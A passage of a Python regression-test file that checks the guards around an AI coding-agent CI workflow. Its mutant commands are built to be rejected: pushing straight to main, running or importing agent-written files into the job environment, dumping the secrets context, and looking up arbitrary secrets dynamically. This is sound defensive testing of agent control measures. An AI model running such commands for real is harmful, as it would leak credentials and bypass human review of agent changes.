#!/usr/bin/env python3
"""Regression probes for the workflow checker; mutated publish code is NEVER run.

Every mutant is a parsed copy of agent-implement.yml run through the REAL
checker (agent-workflows.test.sh's program, exec'd in-process), and asserted to
fail for the reason under test. Only checked-in steps and scripts execute —
route's contract, readiness, configured and report steps, Collect, the
tripwires, the lots job's input step, the comment steps — against local
fixtures, a fake `make` and a fake `gh`. No model, GitHub call, credential or
network is needed.
Run: python3 .github/workflows/agent-regressions.test.py
"""
import contextlib
import copy
import io
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import patch

import yaml

ROOT = Path(__file__).resolve().parents[2]
WORKFLOW = ROOT / ".github/workflows/agent-implement.yml"
WARMUP = ROOT / ".github/workflows/agent-warmup.yml"
SUITE = ROOT / ".github/workflows/agent-workflows.test.sh"
SETTINGS = ROOT / ".claude/settings.json"
GATE_READY = ROOT / ".github/agent-gate-ready"
PROGRAM = SUITE.read_text().split("<<'PY'\n", 1)[1].rsplit("\nPY", 1)[0]
BASE = yaml.safe_load(WORKFLOW.read_text())
WARM = yaml.safe_load(WARMUP.read_text())
READ_TEXT = Path.read_text
GUARD = "bash .github/agent-write-boundary .github/agent-allowed-paths"
DYNAMIC = "${{ secrets[format('CLAUDE_CODE_OAUTH_TOKEN{0}', needs.route.outputs.slot)] }}"
# Built by concatenation so this source never holds the whole shape the
# tripwires look for; the fixtures below write it out on purpose.
KEY = "sk-" + "ant-" + "api03-" + "A1b2C3d4E5f6G7h8"
# A setup token's tail: `+`, `/`, `=`, `.` and `~` cut an alphabet of word
# characters short of the eight a match needs.
ALPHABET_KEY = "sk-" + "ant-" + "a+b/c=d.e~f+g/h"
# Prose holding "sk-or-" inside a word, which a shape with no left boundary
# refused.
PROSE = "the risk-or-reward-ratio of this change is low\n"
FAKE_GH = """gh() { printf '%s\\0' "$@" >> "$GH_CALLS"; printf '\\n' >> "$GH_CALLS"; }
export -f gh
"""


def evaluate(workflow, warmup=None, settings=None):
    """Run the real checker with an in-memory YAML fixture, not a second checker.
    `settings`, when given, stands in for the checked-in .claude/settings.json."""
    fixtures = {WORKFLOW: yaml.safe_dump(workflow)}
    if warmup is not None:
        fixtures[WARMUP] = yaml.safe_dump(warmup)
    if settings is not None:
        fixtures[SETTINGS] = json.dumps(settings)

    def read_text(path, *args, **kwargs):
        return fixtures[path] if path in fixtures else READ_TEXT(path, *args, **kwargs)

    output = io.StringIO()
    with patch.object(Path, "read_text", read_text), \
            patch.object(sys, "argv", [str(SUITE), str(ROOT)]), \
            contextlib.redirect_stdout(output):
        try:
            exec(compile(PROGRAM, str(SUITE), "exec"), {"__name__": "__main__"})
        except SystemExit as exc:
            return exc.code, output.getvalue()
    raise AssertionError("checker did not report a verdict")


def step(workflow, job, step_id):
    return next(s for s in workflow["jobs"][job]["steps"] if s.get("id") == step_id)


def job_steps(workflow, job):
    return workflow["jobs"][job]["steps"]


def named(workflow, job, name):
    return next(s for s in job_steps(workflow, job) if s.get("name") == name)


def claude_step(workflow, job):
    return next(s for s in job_steps(workflow, job) if "claude-code-action" in s.get("uses", ""))


def collect(workflow, job):
    return named(workflow, job, "Collect the patch")


def mutated(mutate, warmup=None):
    workflow = copy.deepcopy(BASE)
    mutate(workflow)
    return workflow


def run_bash(run, cwd, env, prefix=""):
    return subprocess.run(["bash", "-e", "-o", "pipefail", "-c", prefix + run], env=env, cwd=cwd,
                          capture_output=True, text=True, timeout=30)


def tool_path(*names):
    dirs = [os.path.dirname(shutil.which(n) or "") for n in names]
    return os.pathsep.join([d for d in dirs if d] + [os.defpath])


class Checker(unittest.TestCase):
    def assert_verdict(self, workflow, allowed, warmup=None, settings=None):
        status, output = evaluate(workflow, warmup, settings)
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertEqual(status, 0 if allowed else 1,
                         "\n".join(failures) or output.splitlines()[-1])

    def assert_allowed(self, workflow, warmup=None, settings=None):
        self.assert_verdict(workflow, True, warmup, settings)

    def assert_fails_with(self, workflow, substring, warmup=None, settings=None):
        """Rejected, AND for the reason under test — not just rejected somehow.
        A mutant can fail a DIFFERENT check and still "prove" this one wrong."""
        status, output = evaluate(workflow, warmup, settings)
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertNotEqual(status, 0, output)
        self.assertTrue(any(substring in line for line in failures),
                        "no FAIL line contains %r:\n%s" % (substring, "\n".join(failures)))

    def cases(self, cases):
        for mutate, expect in cases:
            with self.subTest(mutation=getattr(mutate, "__name__", str(mutate)), expect=expect):
                self.assert_fails_with(mutated(mutate), expect)


class Baseline(Checker):
    def test_current_workflow_remains_allowed(self):
        self.assert_allowed(BASE)

    def test_current_warmup_remains_allowed(self):
        self.assert_allowed(BASE, warmup=copy.deepcopy(WARM))


class ProbeVersion(Checker):
    """The probe claims a Claude Code version; the pin comment names the one the
    action installs. Read raw, so each mutant edits the file as `open` sees it."""

    def evaluate_with_raw(self, path, edit):
        real_open = open
        edited = edit(READ_TEXT(path))

        def fake_open(file, *args, **kwargs):
            if Path(file) == path:
                return io.StringIO(edited)
            return real_open(file, *args, **kwargs)

        with patch("builtins.open", fake_open):
            return evaluate(BASE)

    def assert_raw_mutant_fails(self, path, edit, substring):
        status, output = self.evaluate_with_raw(path, edit)
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertNotEqual(status, 0, output)
        self.assertTrue(any(substring in line for line in failures),
                        "no FAIL line contains %r:\n%s" % (substring, "\n".join(failures)))

    def test_probe_cli_version_bumped_alone_is_rejected(self):
        self.assert_raw_mutant_fails(
            ROOT / ".github/agent-pick-token",
            lambda t: t.replace('PROBE_CLAUDE_CODE_VERSION="2.1.283"', 'PROBE_CLAUDE_CODE_VERSION="2.1.284"'),
            "installs the Claude Code version the probe claims")

    def test_action_cli_version_bumped_alone_is_rejected(self):
        self.assert_raw_mutant_fails(
            WORKFLOW, lambda t: t.replace("(installs Claude Code 2.1.283)", "(installs Claude Code 2.1.290)", 1),
            "installs the Claude Code version the probe claims")

    def test_quoted_subpath_pin_with_another_cli_is_rejected(self):
        self.assert_raw_mutant_fails(
            WORKFLOW, lambda t: t.replace(
                "uses: anthropics/claude-code-action@", "uses: 'anthropics/claude-code-action/base-action@", 1
            ).replace("(installs Claude Code 2.1.283)", "(installs Claude Code 2.1.290)", 1),
            "installs the Claude Code version the probe claims")

    def test_action_pin_without_its_cli_version_is_rejected(self):
        self.assert_raw_mutant_fails(
            WORKFLOW, lambda t: t.replace(" (installs Claude Code 2.1.283)", "", 1),
            "states the CLI it installs")

    def test_the_pin_comment_matches_the_probe_today(self):
        picker = READ_TEXT(ROOT / ".github/agent-pick-token")
        self.assertIn('PROBE_CLAUDE_CODE_VERSION="2.1.283"', picker)
        self.assertEqual(READ_TEXT(WORKFLOW).count("# v1.0.235 (installs Claude Code 2.1.283)"), 3)


class ShellReading(Checker):
    """The write job's commands are read as commands; these are the mutants
    that beat text matching, and the prose that must stay allowed."""

    def publish_append(self, command):
        return mutated(lambda wf: step(wf, "publish", "build").__setitem__(
            "run", step(wf, "publish", "build")["run"] + "\n" + command + "\n"))

    def test_artifact_execution_and_environment_import_are_rejected(self):
        for command in ('.agent/git push origin HEAD:refs/heads/agent/fake',
                        './.agent/git push origin HEAD:refs/heads/agent/fake',
                        '/usr/bin/git push origin HEAD:refs/heads/agent/fake',
                        'bash ./.agent/setup.sh', 'bash folder/../.agent/setup.sh',
                        'bash "$GITHUB_WORKSPACE/.agent/setup.sh"', 'bash "$SCRIPT"',
                        'SCRIPT=./.agent/setup.sh', 'cat ./.agent/extra >> "$GITHUB_ENV"',
                        'cat folder/../.agent/extra >> "$GITHUB_ENV"',
                        'cat "$GITHUB_WORKSPACE/.agent/extra" >> "$GITHUB_ENV"',
                        'git -c core.hooksPath=./.agent/hooks push origin HEAD:refs/heads/agent/fake',
                        'gh pr create --template ./.agent/template',
                        'bash .agent-lots/pr-body.md', 'cat .openrouter-review/review.md',
                        'gh pr comment "$PR_URL" --body "$(cat .openrouter-review/review.md)"',
                        'gh pr create --base main --head x --title t --body-file .openrouter-review/review.md',
                        'gh pr create --base main --head x --title t --body-file .agent/pr-body.md',
                        'gh pr create --base main --head x --title t -F .agent-lots/pr-body.md',
                        'gh pr create --base main --head x --title t --body-file="$RUNNER_TEMP/agent-text.patch"',
                        'python3 -I .github/agent-neutralise < .agent/pr-body.md > "$RUNNER_TEMP/other.md"',
                        'python3 -I .github/agent-neutralise < .agent-review/review.md > "$RUNNER_TEMP/posted-pr-body.md"',
                        'python3 .agent/setup.py',
                        'printf x > "$RUNNER_TEMP/posted-pr-body.md"',
                        'echo "![x](u)" >> "$RUNNER_TEMP/posted-review.md"'):
            with self.subTest(command=command):
                self.assert_verdict(self.publish_append(command), False)

    def test_a_body_posted_without_its_neutraliser_is_rejected(self):
        """Every --body-file publish passes is a file .github/agent-neutralise
        wrote, earlier in the same step, from the artefact it stands for."""
        def pr_edit(old, new):
            def mutate(wf):
                st = step(wf, "publish", "pr")
                self.assertIn(old, st["run"])
                st["run"] = st["run"].replace(old, new)
            mutate.__name__ = new[:40] or old[:40]
            return mutate

        def neutraliser_after_create(wf):
            st = step(wf, "publish", "pr")
            lines = st["run"].split("\n")
            first = next(i for i, l in enumerate(lines) if "agent-neutralise" in l)
            moved = lines.pop(first)
            lines.insert(first + 2, moved)
            st["run"] = "\n".join(lines)

        n = 'python3 -I .github/agent-neutralise < .agent/pr-body.md > "$RUNNER_TEMP/posted-pr-body.md"\n'
        for mutate, expect in ((pr_edit(n, ""), "a file .github/agent-neutralise wrote earlier"),
                               (neutraliser_after_create, "a file .github/agent-neutralise wrote earlier"),
                               (pr_edit("python3 -I .github/agent-neutralise", "python3 .github/agent-neutralise"),
                                "runs only known commands"),
                               (pr_edit("< .agent-lots/pr-body.md", "< .agent/pr-body.md"),
                                "opens an epic with the body `lots` composed")):
            with self.subTest(mutation=mutate.__name__):
                self.assert_fails_with(mutated(mutate), expect)

    def test_benign_git_author_option_remains_allowed(self):
        def mutate(wf):
            for s in job_steps(wf, "publish"):
                if "run" in s:
                    s["run"] = s["run"].replace("git push origin", "git -c user.name=review-test push origin")
        self.assert_allowed(mutated(mutate))

    def test_normalized_artifact_data_paths_remain_allowed(self):
        def mutate(wf):
            for s in job_steps(wf, "publish"):
                if "run" in s:
                    s["run"] = s["run"].replace(".agent/agent.patch", "./.agent/agent.patch").replace(
                        ".agent/pr-body.md", "./.agent/pr-body.md")
        self.assert_allowed(mutated(mutate))

    def test_inert_or_retargeted_boundary_is_rejected(self):
        for guard in ("bash -n .github/agent-write-boundary .github/agent-allowed-paths",
                      "bash -nv .github/agent-write-boundary .github/agent-allowed-paths",
                      "echo .github/agent-write-boundary .github/agent-allowed-paths",
                      GUARD + " .agent/extra", "bash .agent/guard .github/agent-allowed-paths"):
            with self.subTest(guard=guard):
                def mutate(wf):
                    for s in job_steps(wf, "publish"):
                        if "run" in s:
                            s["run"] = s["run"].replace(GUARD, guard)
                self.assert_verdict(mutated(mutate), False)

    def test_live_process_substitutions_are_rejected(self):
        for command in ('cat <(git push origin HEAD:refs/heads/main)',
                        'printf x >(git push origin HEAD:refs/heads/main)',
                        'echo "$(printf x <(git push origin HEAD:refs/heads/main))"'):
            with self.subTest(command=command):
                self.assert_verdict(self.publish_append(command), False)

    def test_nested_commands_and_unsupported_syntax_fail_closed(self):
        for command in ('echo "$(echo "$(git push origin HEAD:refs/heads/main)")"',
                        'echo `git push origin HEAD:refs/heads/main`',
                        'echo "$(printf ok"', 'echo )', '( git write-tree )'):
            with self.subTest(command=command):
                self.assert_verdict(self.publish_append(command), False)

    def test_literal_shell_examples_and_benign_substitutions_remain_allowed(self):
        for command in ("echo 'Example: <(git push origin HEAD:refs/heads/main)'",
                        'echo "Example: >(git push origin HEAD:refs/heads/main)"',
                        "echo 'Example: $(git push origin HEAD:refs/heads/main)'",
                        "echo 'Example: `git push origin HEAD:refs/heads/main`'",
                        r'echo "Example: \$(git push origin HEAD:refs/heads/main)"',
                        '# Example: <(git push origin HEAD:refs/heads/main)',
                        'echo "$(printf \'%s\' ok)"',
                        'echo "$(echo "$(printf \'%s\' ok)")"'):
            with self.subTest(command=command):
                self.assert_allowed(self.publish_append(command))


class Secrets(Checker):
    """Secrets reach a runner per JOB; each Claude job looks its one slot up
    once, in one pinned form, and nothing else looks anything up."""

    def test_secrets_are_held_per_job(self):
        cases = (("agent", "OPENROUTER_API_KEY"), ("agent-opencode", "ANTHROPIC_API_KEY"),
                 ("agent-opencode", "CLAUDE_CODE_OAUTH_TOKEN"), ("agent-epic", "CLAUDE_CODE_OAUTH_TOKEN_2"),
                 ("review", "OPENROUTER_API_KEY"), ("openrouter-review", "ANTHROPIC_API_KEY"),
                 ("lots", "OPENROUTER_API_KEY"), ("publish", "OPENROUTER_API_KEY"),
                 ("report", "ANTHROPIC_API_KEY"))
        for job, secret in cases:
            with self.subTest(job=job, secret=secret):
                def mutate(wf):
                    target = next(st for st in job_steps(wf, job) if "run" in st)
                    target.setdefault("env", {})["UNUSED_KEY"] = "${{ secrets.%s }}" % secret
                self.assert_fails_with(mutated(mutate), "job `%s` references exactly" % job)

    def test_the_static_four_way_chain_is_rejected(self):
        """downstream-project's form names all four slots, so every Claude runner holds them."""
        chain = ("${{ (needs.route.outputs.slot == '1' && secrets.CLAUDE_CODE_OAUTH_TOKEN) || "
                 "(needs.route.outputs.slot == '2' && secrets.CLAUDE_CODE_OAUTH_TOKEN_2) || '' }}")
        for job in ("agent", "agent-epic", "review"):
            with self.subTest(job=job):
                wf = mutated(lambda w: claude_step(w, job)["with"].__setitem__("claude_code_oauth_token", chain))
                self.assert_fails_with(wf, "job `%s` references exactly" % job)
                self.assert_fails_with(wf, "through the slot route picked")

    def test_model_token_bypassing_the_picked_slot_is_rejected(self):
        for job in ("agent", "agent-epic", "review"):
            with self.subTest(job=job):
                self.assert_fails_with(mutated(lambda w: claude_step(w, job)["with"].__setitem__(
                    "claude_code_oauth_token", "${{ secrets.CLAUDE_CODE_OAUTH_TOKEN_2 }}")),
                    "through the slot route picked")

    def test_dynamic_lookup_of_another_secret_is_rejected(self):
        wf = mutated(lambda w: claude_step(w, "agent")["with"].__setitem__(
            "claude_code_oauth_token", "${{ secrets[format('OTHER{0}', needs.route.outputs.slot)] }}"))
        self.assert_fails_with(wf, "not an arbitrary one")
        self.assert_fails_with(wf, "the only dynamic secret reference")

    def test_dynamic_lookup_indexed_by_anything_else_is_rejected(self):
        self.assert_fails_with(mutated(lambda w: claude_step(w, "review")["with"].__setitem__(
            "claude_code_oauth_token",
            "${{ secrets[format('CLAUDE_CODE_OAUTH_TOKEN{0}', github.event.issue.title)] }}")),
            "in its one pinned form")

    def test_dynamic_lookup_under_an_innocent_key_or_in_another_job_is_rejected(self):
        for job, step_id in (("agent", "snapshot"), ("openrouter-review", "openrouter"),
                             ("route", "select")):
            with self.subTest(job=job):
                self.assert_fails_with(mutated(lambda w: step(w, job, step_id).setdefault(
                    "env", {}).__setitem__("LABEL", DYNAMIC)), "the only dynamic secret reference")

    def test_the_secrets_context_dumped_is_rejected(self):
        self.assert_fails_with(mutated(lambda w: claude_step(w, "review")["with"].__setitem__(
            "claude_code_oauth_token", "${{ fromJSON(toJSON(secrets)).CLAUDE_CODE_OAUTH_TOKEN }}")),
            "the only dynamic secret reference")

    def test_an_arbitrary_secret_as_a_model_credential_is_rejected(self):
        # Each input mutated ALONE, so the check that fired is the one named.
        for key in ("anthropic_api_key", "claude_code_oauth_token"):
            with self.subTest(input=key):
                self.assert_fails_with(mutated(lambda w: claude_step(w, "agent")["with"].__setitem__(
                    key, "${{ secrets.AGENT_PAT }}")), "not an arbitrary one")

    def test_credential_skew_between_readiness_and_model_is_rejected(self):
        def drop_model_oauth_input(wf):
            del claude_step(wf, "agent")["with"]["claude_code_oauth_token"]

        def drop_gate_oauth_env(wf):
            del step(wf, "route", "configured")["env"]["MODEL_TOKEN"]

        def drop_gate_router_env(wf):
            del step(wf, "route", "configured")["env"]["ROUTER_KEY"]

        self.cases(((drop_model_oauth_input, "checks exactly the credentials the implementers"),
                    (drop_gate_oauth_env, "checks exactly the credentials the implementers"),
                    (drop_gate_router_env, "checks exactly the credentials the implementers")))


class Readiness(Checker):
    """route's `configured` step: exactly one Claude credential, and both keys
    for the openrouter runtime."""

    def run_configured(self, present, runtime=None):
        configured = step(BASE, "route", "configured")
        with tempfile.TemporaryDirectory() as tmp:
            output, summary = Path(tmp) / "output", Path(tmp) / "summary"
            env = {"PATH": os.defpath, "GITHUB_OUTPUT": str(output),
                   "GITHUB_STEP_SUMMARY": str(summary), **present}
            if runtime:
                env["RUNTIME"] = runtime
            result = run_bash(configured["run"], tmp, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            return output.read_text().splitlines(), (summary.read_text() if summary.exists() else None)

    def test_either_credential_configures_the_lane_and_both_or_neither_refuse_it(self):
        cases = (({"MODEL_KEY": "k"}, "true", False, False),
                 ({"MODEL_TOKEN": "t"}, "true", False, False),
                 ({"MODEL_KEY": "k", "MODEL_TOKEN": "t"}, "false", True, True),
                 ({}, "false", True, False))
        for present, ready, has_summary, has_problem in cases:
            with self.subTest(present=sorted(present)):
                lines, summary = self.run_configured(present)
                self.assertIn("ready=" + ready, lines)
                problems = [l for l in lines if l.startswith("problem=")]
                self.assertEqual(bool(problems), has_problem, lines)
                if has_problem:
                    self.assertIn("ANTHROPIC_API_KEY", problems[0])
                    self.assertIn("CLAUDE_CODE_OAUTH_TOKEN", problems[0])
                self.assertEqual(summary is not None, has_summary)

    def test_any_token_slot_configures_the_lane_and_the_key_beside_one_refuses(self):
        for slot in ("MODEL_TOKEN", "MODEL_2_TOKEN", "MODEL_3_TOKEN", "MODEL_4_TOKEN"):
            with self.subTest(alone=slot):
                lines, _ = self.run_configured({slot: "t"})
                self.assertIn("ready=true", lines)
                self.assertIn("auth=token", lines)
            with self.subTest(beside_the_key=slot):
                lines, _ = self.run_configured({"MODEL_KEY": "k", slot: "t"})
                self.assertIn("ready=false", lines)
                self.assertFalse([l for l in lines if l.startswith("auth=")])
                self.assertTrue(any(l.startswith("problem=") and "silently ignored" in l for l in lines))
        lines, _ = self.run_configured({"MODEL_KEY": "k"})
        self.assertEqual([l for l in lines if l.startswith("auth=")], ["auth=key"])

    def test_readiness_for_the_openrouter_runtime_needs_both_credentials(self):
        cases = (({"ROUTER_KEY": "r", "MODEL_KEY": "k"}, "true", None),
                 ({"ROUTER_KEY": "r", "MODEL_3_TOKEN": "t"}, "true", None),
                 ({"MODEL_KEY": "k"}, "false", "OPENROUTER_API_KEY"),
                 ({"ROUTER_KEY": "r"}, "false", "review job"),
                 ({}, "false", "OPENROUTER_API_KEY"),
                 ({"ROUTER_KEY": "r", "MODEL_KEY": "k", "MODEL_TOKEN": "t"}, "false", "silently ignored"))
        for present, ready, problem in cases:
            with self.subTest(present=sorted(present)):
                lines, _ = self.run_configured(present, runtime="openrouter")
                self.assertIn("ready=" + ready, lines)
                problems = [l for l in lines if l.startswith("problem=")]
                if problem is None:
                    self.assertFalse(problems)
                else:
                    self.assertTrue(problems and problem in problems[0], lines)


class Route(Checker):
    """route decides, and runs nothing: its steps, their order and their inputs."""

    def test_route_guard_weakened_is_rejected(self):
        def label(wf):
            wf["jobs"]["route"]["if"] = wf["jobs"]["route"]["if"].replace(
                "github.event.label.name == 'agent:go' &&", "")

        def disjunction(wf):
            wf["jobs"]["route"]["if"] += " || true"

        def bot_sender(wf):
            wf["jobs"]["route"]["if"] = wf["jobs"]["route"]["if"].replace(
                "github.event.sender.type == 'User'", "true")

        self.cases(((label, "gated on the `agent:go` label"), (disjunction, "no disjunction"),
                    (bot_sender, "a human applying the label")))

    def test_route_running_anything_is_rejected(self):
        for command in ("npm ci", "make all", "cd src && npm test", "bash .agent/x",
                        "python3 .github/agent-openrouter-review x y z", "bash .github/agent-pick-token"):
            with self.subTest(command=command):
                self.assert_fails_with(mutated(lambda wf: step(wf, "route", "select").__setitem__(
                    "run", step(wf, "route", "select")["run"] + "\n" + command + "\n")), "job `route`")
        self.assert_fails_with(mutated(lambda wf: job_steps(wf, "route").append(
            {"uses": "actions/setup-node@820762786026740c76f36085b0efc47a31fe5020"})),
            "uses no action but the checkout")
        self.assert_fails_with(mutated(lambda wf: step(wf, "route", "contract")["env"].__setitem__(
            "K", "${{ secrets.ANTHROPIC_API_KEY }}")), "only in its readiness step")

    def test_route_steps_out_of_order_are_rejected(self):
        def move(step_id, before):
            def mutate(wf):
                st = job_steps(wf, "route")
                moving = st.pop(next(i for i, s in enumerate(st) if s.get("id") == step_id))
                st.insert(next(i for i, s in enumerate(st) if s.get("id") == before), moving)
            mutate.__name__ = "%s before %s" % (step_id, before)
            return mutate

        self.cases(((move("pick", "gate"), "in that order"), (move("gate", "contract"), "in that order"),
                    (move("gate", "plan"), "in that order"), (move("configured", "select"), "in that order"),
                    (move("contract", "plan"), "in that order")))

    def test_route_step_inputs_misfed_are_rejected(self):
        def select_skippable(wf):
            step(wf, "route", "select")["continue-on-error"] = True

        def plan_skippable(wf):
            step(wf, "route", "plan")["continue-on-error"] = True

        def plan_runtime_literal(wf):
            step(wf, "route", "plan")["env"]["RUNTIME"] = "claude"

        def plan_only_for_epics(wf):
            step(wf, "route", "plan")["if"] = "steps.configured.outputs.ready == 'true' && false"

        def contract_on_epics(wf):
            step(wf, "route", "contract")["if"] = "steps.configured.outputs.ready == 'true'"

        def contract_reads_labels(wf):
            step(wf, "route", "contract")["env"]["ISSUE_LABELS"] = "${{ toJSON(github.event.issue.labels.*.name) }}"

        def upload_always(wf):
            del next(s for s in job_steps(wf, "route")
                     if str(s.get("uses", "")).startswith("actions/upload-artifact@"))["if"]

        def problem_folds_pick(wf):
            wf["jobs"]["route"]["outputs"]["problem"] = wf["jobs"]["route"]["outputs"]["problem"].replace(
                " }}", " || steps.pick.outputs.problem }}")

        def problem_drops_gate(wf):
            wf["jobs"]["route"]["outputs"]["problem"] = wf["jobs"]["route"]["outputs"]["problem"].replace(
                " || steps.gate.outputs.problem", "")

        def no_slot_index(wf):
            del wf["jobs"]["route"]["outputs"]["slot_index"]

        def timeout(wf):
            wf["jobs"]["route"]["timeout-minutes"] = 5

        self.cases(((select_skippable, "cannot be skipped"),
                    (plan_skippable, "the epic plan and the open-PR cap"),
                    (plan_runtime_literal, "the epic plan and the open-PR cap"),
                    (plan_only_for_epics, "run for every configured issue"),
                    (contract_on_epics, "only when the issue is not an epic"),
                    (contract_reads_labels, "read off the event's body alone"),
                    (upload_always, "the only upload in `route` is the epic plan"),
                    (problem_folds_pick, "a pick refusal is not folded into it"),
                    (problem_drops_gate, "carries every refusal made before a model"),
                    (no_slot_index, "route outputs the pick's `slot_index`"),
                    (timeout, "10 minutes")))

    def test_select_step_runs_the_checked_in_script(self):
        select = step(BASE, "route", "select")
        for labels, expect in ((["agent:go"], ["runtime=claude"]),
                               (["agent:go", "agent:runtime:openrouter"],
                                ["runtime=openrouter", "model=openai/gpt-5.3-codex"])):
            with self.subTest(labels=labels), tempfile.TemporaryDirectory() as tmp:
                output = Path(tmp) / "output"
                env = {"PATH": os.environ["PATH"], "GITHUB_OUTPUT": str(output),
                       "ISSUE_LABELS": json.dumps(labels), "OPENROUTER_DEV_MODEL": ""}
                result = run_bash(select["run"], ROOT, env)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(output.read_text().splitlines(), expect)


class Contract(Checker):
    """The issue contract: `agent:go` alone, a `## Tests to land` section, and
    an exact `## Reproduction` heading as what owes a RED run."""

    def run_contract(self, body):
        contract = step(BASE, "route", "contract")
        with tempfile.TemporaryDirectory() as tmp:
            output = Path(tmp) / "output"
            result = run_bash(contract["run"], tmp, {"PATH": os.defpath, "GITHUB_OUTPUT": str(output),
                                                      "ISSUE_BODY": body})
            return result.returncode, output.read_text() if output.exists() else ""

    TESTS = "## Tests to land\n- Named regression\n"
    NEAR_MISSES = ("## Reproduction steps", "## Reproduction:", "## reproduction", " ## Reproduction",
                   "### Reproduction", "# Reproduction", "##Reproduction", "## REPRODUCTION\r",
                   "## Steps to reproduce", "## To Reproduce", "## Repro", "## Repro: run x", "## Reproduce")

    def test_reproduction_is_read_off_the_issue_body(self):
        t = self.TESTS
        cases = (("with content", "Fix it.\n\n## Reproduction\nRun x, see y.\n\n" + t, "true"),
                 ("absent", "Build it.\n\n" + t, "false"),
                 ("words in prose", "I will add a ## Reproduction section later.\n\n" + t, "false"),
                 ("trailing blanks", "Fix it.\n\n## Reproduction  \nRun x.\n\n" + t, "true"),
                 ("prose mentioning it", "Fix it. Steps to reproduce are below.\nrepro: run x\n\n" + t, "false"),
                 ("a fenced comment under it",
                  "Fix it.\n\n## Reproduction\n```bash\n# reproduce with the July pack\nmake x\n```\n\n" + t, "true"),
                 ("a tilde fence", "Fix it.\n\n## Reproduction\n~~~\n## Repro\n~~~\n\n" + t, "true"),
                 ("an issue reference", "Fix it.\n\n#45 reproduces on staging\n\n" + t, "false"),
                 ("reprocessing", "Build it.\n\n## Reprocessing the pack\nx\n\n" + t, "false"),
                 ("reproducibility", "Build it.\n\n## Reproducibility notes\nx\n\n" + t, "false"))
        for label, body, expected in cases:
            with self.subTest(case=label):
                status, output = self.run_contract(body)
                self.assertEqual(status, 0, output)
                self.assertEqual(output.strip(), "reproduction=" + expected)

    def test_an_exact_reproduction_with_no_content_is_refused_before_any_spend(self):
        """`# on staging` as the first line under it reads as an H1, which ends
        the section: read as none, the RED run it owes was silently dropped."""
        t = self.TESTS
        bodies = {"an H1 first line": "Fix it.\n\n## Reproduction\n# on staging, run the July import\nsee it\n\n" + t,
                  "nothing under it": "Fix it.\n\n## Reproduction\n\n" + t,
                  "empty, CRLF": "Fix it.\r\n\r\n## Reproduction\r\n\r\n## Tests to land\r\n- A case\r\n",
                  "blanks only, at the end": t + "\n## Reproduction\n \t\n"}
        for label, body in bodies.items():
            with self.subTest(case=label):
                status, output = self.run_contract(body)
                self.assertNotEqual(status, 0, output)
                self.assertIn("problem=the issue's `## Reproduction` section has no content", output)
                self.assertIn("a leading `#`", output)
                self.assertNotIn("reproduction=", output)
        status, output = self.run_contract("Fix it.\n\n## Reproduction\nrun x\n# then this\n\n" + t)
        self.assertEqual((status, output.strip()), (0, "reproduction=true"))

    def test_more_than_one_reproduction_heading_is_refused_before_any_spend(self):
        """The awk reading accumulates every `## Reproduction` section and
        section() reads only the first, so two headings are refused rather
        than read two ways; one heading still owes its RED run."""
        t = self.TESTS
        bodies = {"empty then content": "Fix it.\n\n## Reproduction\n\n## Reproduction\nRun x.\n\n" + t,
                  "both with content": "Fix it.\n\n## Reproduction\nRun x.\n\n" + t + "\n## Reproduction\nRun y.\n",
                  "CRLF": "Fix it.\r\n\r\n## Reproduction\r\nRun x.\r\n## Reproduction \r\nRun y.\r\n\r\n" + t}
        for label, body in bodies.items():
            with self.subTest(case=label):
                status, output = self.run_contract(body)
                self.assertNotEqual(status, 0, output)
                self.assertIn("problem=the issue has more than one `## Reproduction` section", output)
                self.assertIn("merge them", output)
                self.assertNotIn("reproduction=", output)
        status, output = self.run_contract("Fix it.\n\n## Reproduction\nRun x.\n\n" + t)
        self.assertEqual((status, output.strip()), (0, "reproduction=true"))

    def test_a_near_miss_reproduction_heading_is_refused_before_any_spend(self):
        for heading in self.NEAR_MISSES:
            with self.subTest(heading=heading):
                status, output = self.run_contract("Fix it.\n\n" + heading + "\nRun x.\n\n" + self.TESTS)
                self.assertNotEqual(status, 0, output)
                self.assertIn("problem=the issue has a reproduction heading that is not exactly "
                              "`## Reproduction`", output)
                self.assertNotIn("reproduction=", output)

    def test_the_epic_planner_reads_a_near_miss_as_the_contract_step_does(self):
        """An epic's lots are held to route's contract by agent-plan-epic, not
        by the contract step: the two readings must agree on every body."""
        from importlib.machinery import SourceFileLoader
        sys.dont_write_bytecode = True  # no __pycache__ left under .github/
        planner = SourceFileLoader("agent_plan_epic", str(ROOT / ".github/agent-plan-epic")).load_module()
        t = self.TESTS
        bodies = ["Fix it.\n\n## Reproduction\nRun x, see y.\n\n" + t,
                  "Fix it. Steps to reproduce are below.\nrepro: run x\n\n" + t,
                  "Fix it.\n\n## Reproduction\n```bash\n# reproduce with the July pack\nmake x\n```\n\n" + t,
                  "Fix it.\n\n## Reproduction\n~~~\n## Repro\n~~~\n\n" + t,
                  "Fix it.\n\n#45 reproduces on staging\n\n" + t,
                  "Build it.\n\n## Reprocessing the pack\nx\n\n" + t,
                  "Build it.\n\n## Reproducibility notes\nx\n\n" + t]
        bodies += ["Fix it.\n\n" + h + "\nRun x.\n\n" + t for h in self.NEAR_MISSES]
        for body in bodies:
            with self.subTest(body=body[:50]):
                status, output = self.run_contract(body)
                refused = status != 0 and "not exactly `## Reproduction`" in output
                self.assertEqual(planner.near_miss_reproduction(body), refused, output)

    def test_the_contract_step_and_the_epic_planner_end_a_section_at_the_same_line(self):
        """A single issue and a lot carrying the same text owe the same RED run
        and name the same cases: both readers end a section at the next ATX
        heading of level 1 or 2, and at nothing else."""
        from importlib.machinery import SourceFileLoader
        sys.dont_write_bytecode = True  # no __pycache__ left under .github/
        planner = SourceFileLoader("agent_plan_epic", str(ROOT / ".github/agent-plan-epic")).load_module()
        t = self.TESTS
        repro = "Fix it.\n\n## Reproduction\n"
        bodies = {
            "an H1 inside Reproduction": repro + "# on staging, run the July import\nsee the 500\n\n" + t,
            "a tab H1 inside Reproduction": repro + "#\ton staging\nsee the 500\n\n" + t,
            "an H1 inside Tests to land": repro + "run x\n\n## Tests to land\n# unit\n- A case\n",
            "an H3 inside Reproduction": repro + "### On staging\nrun x\n\n" + t,
            "an H3 inside Tests to land": repro + "run x\n\n## Tests to land\n### Unit\n- A case\n",
